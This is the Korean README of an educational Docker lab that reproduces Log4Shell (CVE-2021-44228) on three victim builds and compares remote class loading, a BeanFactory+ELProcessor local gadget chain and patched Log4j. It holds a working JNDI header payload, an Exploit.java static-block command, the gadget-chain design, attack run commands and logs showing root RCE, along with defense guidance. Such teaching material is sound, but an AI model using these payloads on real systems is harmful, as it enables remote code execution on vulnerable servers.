# Log4Shell 비교 실습 환경 (log4shell-lab-open)

⚠️ 본 프로젝트는 교육·연구 목적의 취약점 재현 환경입니다. 허가 없는 시스템에 대한 사용은 불법입니다.

> **share-adda-api** (Spring Boot + 내장 Tomcat) 기반  
> Docker Compose로 3개 조건을 동시 재현하여 Log4Shell(CVE-2021-44228)의 공격 성립/차단 경계를 비교 실증

---

## 1. 프로젝트 개요

Log4Shell은 Apache Log4j 2.0-beta9 ~ 2.14.1에 존재하는 JNDI Lookup 취약점(CVE-2021-44228)으로, 사용자 입력이 로그 메시지에 포함될 때 원격 코드 실행(RCE)이 가능하다.

본 실습은 **동일한 웹 애플리케이션**을 JDK 버전과 Log4j 버전만 달리하여 3개 컨테이너로 배포하고, 격리된 Docker 네트워크 안에서 공격을 시도하여 각 조건의 성공/실패를 비교한다.

### 비교 매트릭스 (실증 결과)

| 조건 | 컨테이너 | Log4j | JDK | trustURLCodebase | 공격 경로 | RCE |
|:----:|:--------:|:-----:|:---:|:----------------:|:---------:|:---:|
| ① | victim-v1 | 2.14.1 | 8u181 | **true** | 원격 클래스 로딩 | **성공** |
| ② | victim-v2 | 2.14.1 | 8u212 | **false** | 원격 클래스 로딩 | 차단 |
| ③ | victim-v2 | 2.14.1 | 8u212 | **false** | **로컬 가젯 체인** | **성공** |
| ④ | victim-v3 | 2.17.1 | 11 | — | 모든 경로 | 차단 |

> **핵심 발견**: 조건③에서 `trustURLCodebase=false`여도 victim 클래스패스에 존재하는 Tomcat의 BeanFactory+ELProcessor를 활용한 로컬 가젯 체인으로 RCE가 가능하다.

---

## 2. 아키텍처

```
┌──────────────────────────────────────────────────────────────┐
│                   labnet (internal: true)                      │
│                    외부 인터넷 완전 차단                          │
│                                                                │
│  ┌──────────────────┐  LDAP(:1389)  ┌───────────────────┐     │
│  │  attacker         │◄────────────│  victim-v1 :8182   │     │
│  │                   │────────────►│  JDK 8u181         │     │
│  │  [1] marshalsec   │ HTTP(:8888) │  log4j 2.14.1      │     │
│  │      LDAP :1389   │ Exploit.cls │  trustURLCodebase   │     │
│  │  (원격 클래스 로딩) │             │  = true             │     │
│  │                   │             └───────────────────┘     │
│  │  [2] GadgetLDAP   │                                       │
│  │      LDAP :1390   │  LDAP(:1390) ┌───────────────────┐    │
│  │  (로컬 가젯 체인)  │◄────────────│  victim-v2 :8182   │    │
│  │   BeanFactory     │             │  JDK 8u212         │    │
│  │   + ELProcessor   │  (HTTP 불필요)│  log4j 2.14.1     │    │
│  │                   │             │  trustURLCodebase   │    │
│  │  [3] python3 HTTP │             │  = false            │    │
│  │      :8888        │             │  Tomcat 9.0.46 ★    │    │
│  └──────────────────┘             └───────────────────┘    │
│                                                              │
│                        (LDAP 질의 없음) ┌───────────────────┐  │
│                                        │  victim-v3 :8182   │  │
│                                        │  JDK 11            │  │
│                                        │  log4j 2.17.1      │  │
│                                        └───────────────────┘  │
│  ┌──────────────┐                                             │
│  │  lab-mongo    │  MongoDB 5.0 (앱 의존성)                    │
│  │  :27017       │                                            │
│  └──────────────┘                                             │
└──────────────────────────────────────────────────────────────┘

★ Tomcat 9.0.46 < 9.0.63 (BeanFactory 패치 이전) → 로컬 가젯 체인 가능
```

---

## 3. 공격 체인 (Attack Flow)

```
① 공격자가 HTTP 헤더에 페이로드 삽입
   curl -H "X-Api-Version: ${jndi:ldap://attacker:1389/Exploit}" http://victim-v1:8182/

② RequestHeaderLogger 필터가 헤더 값을 Log4j로 기록
   logger.info("Header X-Api-Version: " + apiVer);

③ Log4j 2.14.1이 ${jndi:ldap://...} 패턴을 인식 → JNDI Lookup 발화

④ victim의 JVM이 attacker:1389 (marshalsec LDAP 서버)에 질의

⑤ marshalsec가 LDAP Reference 응답 반환
   → "http://attacker:8888/Exploit.class를 다운로드하라"

⑥ trustURLCodebase=true인 경우 (JDK 8u181):
   victim이 HTTP로 Exploit.class 다운로드 → 클래스 로딩 → static 초기화 블록 실행

⑦ RCE 성공: /tmp/pwned 파일 생성
   - uid, hostname, 타임스탬프 기록
```

### 조건③ 로컬 가젯 체인 (BeanFactory + ELProcessor)

조건②에서 `trustURLCodebase=false`로 원격 클래스 로딩이 차단되었지만, **공격자의 LDAP 서버가 반환하는 Reference를 변경하면 로컬 클래스만으로 RCE가 가능하다**.

```
조건③ 공격 체인 (로컬 가젯 체인):

① ~ ④ 동일 (Log4j JNDI lookup → LDAP 질의)

⑤' GadgetLDAP 서버가 직렬화된 ResourceRef를 LDAP 응답으로 반환:
    - javaSerializedData = 직렬화된 ResourceRef 객체
    - ResourceRef.factory    = org.apache.naming.factory.BeanFactory
    - ResourceRef.className  = javax.el.ELProcessor
    - StringRefAddr: forceString = "x=eval", x = EL 표현식

⑥' victim의 JNDI가 javaSerializedData를 역직렬화 → ResourceRef 복원:
    1) NamingManager가 BeanFactory.getObjectInstance(ResourceRef) 호출
    2) instanceof ResourceRef 체크 통과! (일반 Reference와의 핵심 차이)
    3) BeanFactory가 ELProcessor 인스턴스 생성
    4) forceString에 따라 eval() 메서드 호출
    5) EL 표현식 → Nashorn JavaScript → Runtime.exec() → RCE!

⑦' RCE 성공: /tmp/pwned-local 파일 생성
    → 원격 클래스 다운로드 없이 로컬 클래스만으로 달성!
```

**전제 조건**:
- victim 클래스패스에 `BeanFactory` → `tomcat-embed-core` (Spring Boot 내장)
- victim 클래스패스에 `ELProcessor` → `tomcat-embed-el` (Spring Boot 내장)
- Tomcat **< 9.0.63** (2022년 5월 BeanFactory 패치 이전)
- 본 환경: **Tomcat 9.0.46** → 패치 이전 ✓

### 각 조건에서의 차단 지점

| 조건 | 차단 지점 | 설명 |
|:----:|:--------:|------|
| ① | 없음 (RCE 성공) | 모든 단계가 통과하여 원격 코드 실행 달성 |
| ② | ⑥단계 — trustURLCodebase | JNDI lookup과 LDAP 질의는 발생하지만, 원격 클래스 로딩을 거부 |
| ③ | 없음 (RCE 성공) | trustURLCodebase 우회 — 로컬 가젯 체인으로 원격 클래스 불필요 |
| ④ | ③단계 — Log4j 패치 | Log4j 2.17.1은 JNDI lookup 기본 비활성화. LDAP 질의 자체가 없음 |

---

## 4. 디렉토리 구조

```
log4shell-lab-open/
├── docker-compose.yml          # 전체 서비스 정의 (5개 컨테이너)
├── share-adda-api/             # 피해 대상 앱 소스 (공통)
├── RequestHeaderLogger.java    # 헤더→Log4j 로깅 필터 (공통)
│
├── victim-v1/
│   └── Dockerfile              # 조건①: JDK 8u181 + log4j 2.14.1
├── victim-v2/
│   └── Dockerfile              # 조건②: JDK 8u212 + log4j 2.14.1
├── victim-v3/
│   └── Dockerfile              # 조건④: JDK 11   + log4j 2.17.1
│
└── attacker/
    ├── Dockerfile              # marshalsec + GadgetLDAP 빌드
    ├── Exploit.java            # 양성 PoC 페이로드 (원격 클래스 로딩)
    ├── GadgetLDAPServer.java   # 로컬 가젯 체인 LDAP 서버
    ├── entrypoint.sh           # HTTP(:8888) + LDAP(:1389,:1390) 기동
    ├── attack.sh               # 원격 클래스 로딩 공격 (3개 victim)
    └── attack-gadget.sh        # 로컬 가젯 체인 공격 (victim-v2)
```

---

## 5. 핵심 컴포넌트 설명

### 5.1 RequestHeaderLogger.java — 취약점 발화 지점

원본 share-adda-api의 LoggingFilter는 URI 경로와 응답 시간만 기록하고, **헤더 값을 Log4j로 기록하지 않는다**. 즉, 취약한 Log4j가 존재해도 사용자 입력이 Log4j까지 도달하지 않으면 공격이 성립하지 않는다.

이는 **취약점 존재(vulnerability)와 공격 가능성(exploitability)의 차이**를 보여주는 중요한 포인트다.

RequestHeaderLogger는 실제 운영 환경에서 흔히 볼 수 있는 헤더 로깅 패턴을 재현하기 위해 추가한 필터:

```java
@Component
@Order(Ordered.HIGHEST_PRECEDENCE)   // Spring Security보다 먼저 실행
public class RequestHeaderLogger implements Filter {
    private static final Logger logger = LoggerFactory.getLogger(RequestHeaderLogger.class);

    @Override
    public void doFilter(...) {
        String apiVer = req.getHeader("X-Api-Version");
        if (apiVer != null) logger.info("Header X-Api-Version: " + apiVer);
        // ↑ 문자열 연결(+)로 사용자 입력이 Log4j에 그대로 전달 → JNDI lookup 발화
        filterChain.doFilter(servletRequest, servletResponse);
    }
}
```

**발표 포인트**: `logger.info("Header: " + userInput)` 처럼 문자열 연결로 사용자 입력을 Log4j에 전달하는 패턴이 공격의 전제 조건이다.

### 5.2 Exploit.java — 양성 PoC 페이로드

```java
public class Exploit {
    static {
        Runtime.getRuntime().exec(new String[]{
            "/bin/sh", "-c",
            "id > /tmp/pwned; hostname >> /tmp/pwned; echo 'PWNED ...' >> /tmp/pwned"
        });
    }
}
```

- **static 초기화 블록**: 클래스가 JVM에 로딩되는 순간 자동 실행
- 실제 피해 없이 "코드 실행이 일어났다"는 사실만 증명
- `--release 8`로 컴파일하여 JDK 8/11 모두 호환

### 5.3 SLF4J 바인딩 처리

Spring Boot은 기본적으로 `logback-classic`을 SLF4J 바인딩으로 사용한다. Log4Shell 재현을 위해서는 `log4j-slf4j-impl`이 바인딩을 가져가야 한다:

```
제외 대상 (spring-boot-maven-plugin excludes):
  ├── logback-classic      ← SLF4J 바인딩 경쟁 제거
  ├── logback-core         ← logback 의존성 제거
  └── log4j-to-slf4j       ← log4j→SLF4J 브릿지 제거 (순환 방지)

결과: SLF4J → log4j-slf4j-impl → Log4j Core (취약한 경로 활성화)
```

### 5.4 GadgetLDAPServer.java — 로컬 가젯 체인 LDAP 서버

marshalsec의 LDAPRefServer는 단순 Reference(remote codebase)만 전송하므로, `trustURLCodebase=false` 환경에서 무력하다. GadgetLDAPServer v2는 UnboundID SDK(marshalsec 내장)를 활용하여 **직렬화된 ResourceRef**를 LDAP 응답으로 반환한다:

```
LDAP 응답 (javaSerializedData):
  ├── javaClassName      = java.lang.String (형식적)
  └── javaSerializedData = 직렬화된 ResourceRef (1042 bytes)
        ├── className    = javax.el.ELProcessor
        ├── factory      = org.apache.naming.factory.BeanFactory
        ├── forceString  = "x=eval"       ← eval() 메서드를 "x" setter로 매핑
        └── x            = <EL표현식>      ← Nashorn JS → Runtime.exec()
```

**왜 javaSerializedData인가?**
- LDAP의 `javaNamingReference` → 일반 `javax.naming.Reference` 생성
- BeanFactory는 `obj instanceof ResourceRef` (Tomcat 하위 클래스) 체크 → 일반 Reference 거부
- `javaSerializedData`로 `ResourceRef` 직렬화 전송 → 역직렬화 시 `ResourceRef` 인스턴스 복원
- JDK 8u212는 `trustSerialData` 체크 없음 (8u271에서 도입) → 직렬화 데이터 신뢰
- 컴파일 시 `tomcat-embed-core-9.0.46.jar` 필요 (ResourceRef 클래스 제공)

EL 표현식 체인:
```
ELProcessor.eval() → ScriptEngineManager → Nashorn("js")
  → java.lang.Runtime.getRuntime().exec(["/bin/sh","-c","<명령>"])
```

### 5.5 attacker 컨테이너

세 가지 서버를 동시 실행:

| 서비스 | 포트 | 역할 |
|--------|------|------|
| marshalsec LDAPRefServer | 1389 | JNDI Reference → HTTP codebase 리다이렉트 (원격 클래스 로딩) |
| GadgetLDAPServer | 1390 | JNDI Reference → BeanFactory+ELProcessor (로컬 가젯 체인) |
| python3 http.server | 8888 | Exploit.class 파일 서빙 (원격 클래스 로딩용) |

---

## 6. 실행 방법

### 사전 요구 사항
- Docker Desktop (Windows/Mac) 또는 Docker Engine (Linux)
- Docker Compose v2+
- 최소 4GB 메모리 (Maven 빌드 시)

### 빌드 및 실행

```bash
# 전체 빌드 (최초 실행 시 ~5분 소요, 이후 캐시 활용)
docker compose build

# 모든 컨테이너 시작
docker compose up -d

# 약 20초 대기 (Spring Boot 기동 시간)

# 공격 실행
docker exec attacker sh /attacker/attack.sh
```

### 결과 확인 (원격 클래스 로딩)

```bash
# 1. LDAP 서버 로그
docker logs attacker 2>&1 | grep "Send LDAP"

# 2. HTTP 서버 로그 — 어떤 victim이 Exploit.class를 다운로드했는지 확인
docker exec attacker cat /attacker/http.log

# 3. RCE 성공 여부
docker exec victim-v1 cat /tmp/pwned   # ← RCE 성공
docker exec victim-v2 cat /tmp/pwned   # ← 파일 없음 (trustURLCodebase=false)
docker exec victim-v3 cat /tmp/pwned   # ← 파일 없음 (log4j 2.17.1)
```

### 로컬 가젯 체인 공격 (조건 ③)

```bash
# 로컬 가젯 체인 공격 실행
docker exec attacker sh /attacker/attack-gadget.sh

# 결과 확인
docker exec victim-v2 cat /tmp/pwned-local  # ← 로컬 가젯 체인 RCE 성공!
docker exec victim-v3 cat /tmp/pwned-local  # ← 파일 없음 (log4j 2.17.1)

# Gadget LDAP 서버 로그 확인
docker exec attacker cat /attacker/gadget-ldap.log
```

### 실제 실행 결과 (2026-12-12)

**조건① victim-v1 — 원격 클래스 로딩 RCE 성공**:
```
$ docker exec victim-v1 cat /tmp/pwned
uid=0(root) gid=0(root) groups=0(root)
6bcaeef23a7e
PWNED by remote class load @ Sat Dec 12 11:02:13 UTC 2026
```

**조건② victim-v2 원격 클래스 로딩**: `No such file or directory` (trustURLCodebase 차단)

**조건③ victim-v2 로컬 가젯 체인 — RCE 성공**:
```
$ docker exec victim-v2 cat /tmp/pwned-local
uid=0(root) gid=0(root) groups=0(root)
6381bd69a1a8
PWNED by LOCAL GADGET CHAIN BeanFactory+ELProcessor
Sat Dec 12 17:16:53 UTC 2026
```

**victim-v2 로그에서 가젯 체인 성공 증거**:
```
Header X-Api-Version: javax.el.ELProcessor@2b5e4d98
```
→ Log4j JNDI lookup이 ELProcessor 인스턴스를 반환 = BeanFactory 가젯 체인이 동작한 증거

**attacker gadget-ldap.log**:
```
[*] ResourceRef serialized: 1042 bytes
[*] LDAP query received: Exploit
[*] Sending serialized ResourceRef (BeanFactory gadget)...
[+] Serialized ResourceRef sent! (1042 bytes)
```

**조건④ victim-v3**: `No such file or directory` (log4j 2.17.1 패치)

**attacker HTTP 로그** — victim-v1만 Exploit.class를 가져감:
```
172.18.0.6 - - [12/Dec/2026 11:01:22] "GET /Exploit.class HTTP/1.1" 200 -
```

### 정리

```bash
docker compose down
```

---

## 7. 각 Dockerfile 핵심 차이점

### victim-v1 (조건 ①)
```dockerfile
FROM openjdk:8u181-jre                    # trustURLCodebase 기본 true
ENTRYPOINT ["java",
  "-Dcom.sun.jndi.ldap.object.trustURLCodebase=true",  # 명시적 설정
  "-jar", "app.jar"]
```

### victim-v2 (조건 ②)
```dockerfile
FROM openjdk:8u212-jre                    # trustURLCodebase 기본 false
ENTRYPOINT ["java",
  "-Dcom.sun.jndi.ldap.object.trustURLCodebase=false", # 명시적 설정
  "-jar", "app.jar"]
```

### victim-v3 (조건 ④)
```dockerfile
FROM eclipse-temurin:11-jre-jammy         # 최신 JDK
# pom.xml에서 log4j 2.14.1 → 2.17.1로 교체
RUN sed -i '/<artifactId>log4j-core<\/artifactId>/{n;s|2.14.1|2.17.1|}' pom.xml
ENTRYPOINT ["java", "-jar", "app.jar"]
```

---

## 8. 발표 슬라이드 활용 가이드

### 슬라이드 ①: 취약점 개요
- CVE-2021-44228, CVSS 10.0
- 영향 범위: Log4j 2.0-beta9 ~ 2.14.1
- 핵심: 사용자 입력 → 로그 메시지 → JNDI Lookup → 원격 코드 실행

### 슬라이드 ②: 공격 체인 다이어그램
- 위 "3. 공격 체인" 의 7단계 플로우 사용
- 각 조건별 차단 지점을 색상으로 표시

### 슬라이드 ③: vulnerability vs exploitability
- 원본 앱(LoggingFilter)은 헤더 값을 Log4j로 안 보냄 → 취약점은 있지만 공격 불가
- RequestHeaderLogger 추가 후 → 공격 가능
- **교훈**: 취약한 라이브러리가 있다고 무조건 공격 가능한 건 아니다. 사용자 입력이 취약한 함수까지 도달하는 "데이터 흐름"이 존재해야 한다.

### 슬라이드 ④: 비교 매트릭스 (핵심 슬라이드)
- 4개 조건의 결과를 표로 정리 (①②③④)
- 각 조건에서 LDAP 로그, HTTP 로그, /tmp/pwned 존재 여부를 스크린샷으로 첨부

### 슬라이드 ⑤: 로컬 가젯 체인 (핵심 실험)
- **trustURLCodebase=false 우회 기법**
- BeanFactory + ELProcessor 가젯 체인 다이어그램:
  ```
  LDAP 응답 → Reference(BeanFactory) → ELProcessor.eval()
    → Nashorn JS → Runtime.exec() → RCE!
  ```
- 전제 조건: Tomcat < 9.0.63 (BeanFactory 패치 이전)
- 본 환경: Tomcat 9.0.46 → 패치 이전이므로 공격 성공
- **교훈**: JDK 업데이트만으로는 불충분. Log4j 패치가 근본적 해결책

### 슬라이드 ⑥: 라이브 데모 (선택)
```bash
# 데모 1: 원격 클래스 로딩 (약 1분)
docker exec attacker sh /attacker/attack.sh
docker exec victim-v1 cat /tmp/pwned

# 데모 2: 로컬 가젯 체인 (약 1분)
docker exec attacker sh /attacker/attack-gadget.sh
docker exec victim-v2 cat /tmp/pwned-local
```

### 슬라이드 ⑦: 방어 계층 요약
| 계층 | 방어 수단 | 차단 범위 | 적용 대상 |
|:----:|----------|----------|----------|
| 1 (근본) | **Log4j 2.17.1+ 업그레이드** | 원격+로컬 모두 차단 | 모든 환경 |
| 2 (JDK) | JDK 8u191+ / 11.0.1+ 사용 | 원격 클래스 로딩만 차단 | 즉시 패치 불가 시 |
| 2' (JDK) | JDK 8u271+ / 11.0.9+ 사용 | `trustSerialData=false` → 직렬화 역직렬화 차단 | 가젯 체인 완화 |
| 2'' (Tomcat) | Tomcat 9.0.63+ 사용 | BeanFactory `forceString` 제거 → 가젯 차단 | JDK만 업데이트 시 |
| 3 (코드) | 사용자 입력의 Log4j 전달 차단 | 근본 원인 제거 | 개발 단계 |
| 4 (운영) | WAF에서 `${jndi:` 패턴 차단 | 긴급 대응 | 운영 환경 |

> **핵심**: 계층 2(JDK 업데이트)만으로는 로컬 가젯 체인에 무방비. **Log4j 패치(계층 1)가 유일한 근본 해결책**.

---

## 9. 기술적 배경 메모

### trustURLCodebase 타임라인
| JDK 버전 | 기본값 | 비고 |
|----------|--------|------|
| 8u121 미만 | property 자체가 없음 (암묵적으로 원격 로딩 허용) | RMI/CORBA/LDAP 모두 원격 로딩 허용 |
| 8u121 ~ 8u181 | RMI만 false, CORBA(COS Naming)용은 별개 property | LDAP은 여전히 원격 로딩 가능 |
| 8u191 이상 | 전부 false | LDAP 포함 원격 클래스 로딩 차단 |
| 11.0.1 이상 | 전부 false | 동일 |

> **참고**: Docker Hub의 `openjdk:8u181-jre` 이미지는 보안 패치가 백포트되어 있어 `trustURLCodebase`가 `false`로 동작할 수 있다. 본 실습에서는 `-Dcom.sun.jndi.ldap.object.trustURLCodebase=true`를 명시적으로 설정하여 원래의 8u181 동작을 재현했다.

### SLF4J 바인딩 충돌 해결
Spring Boot 기본 구성에서는 `logback-classic`이 SLF4J 바인딩을 차지한다. Log4j가 취약하더라도 로그 메시지가 Logback으로 가면 JNDI Lookup이 발동하지 않는다. `spring-boot-maven-plugin`의 `<excludes>`로 logback을 제거하고, `log4j-to-slf4j` 브릿지도 제거하여 `log4j-slf4j-impl`이 바인딩을 가져가도록 구성했다.

---

## 10. 참고 자료

- [CVE-2021-44228 — Apache Log4j RCE](https://nvd.nist.gov/vuln/detail/CVE-2021-44228)
- [marshalsec — Java Unmarshaller Security](https://github.com/mbechler/marshalsec)
- [share-adda-api — 원본 피해 대상 앱](https://github.com/apptechxonia/share-adda-api)
- [Log4j 버전별 패치 내역](https://logging.apache.org/log4j/2.x/security.html)
- [trustURLCodebase 변경 이력 (Oracle Critical Patch Updates)](https://www.oracle.com/security-alerts/)
- [Exploiting JNDI Injections in Java — Michael Stepankin (Veracode)](https://www.veracode.com/blog/research/exploiting-jndi-injections-java) — BeanFactory+ELProcessor 가젯 체인 원본 연구
- [Apache Tomcat BeanFactory 패치 (9.0.63)](https://tomcat.apache.org/security-9.html) — forceString 속성 제거
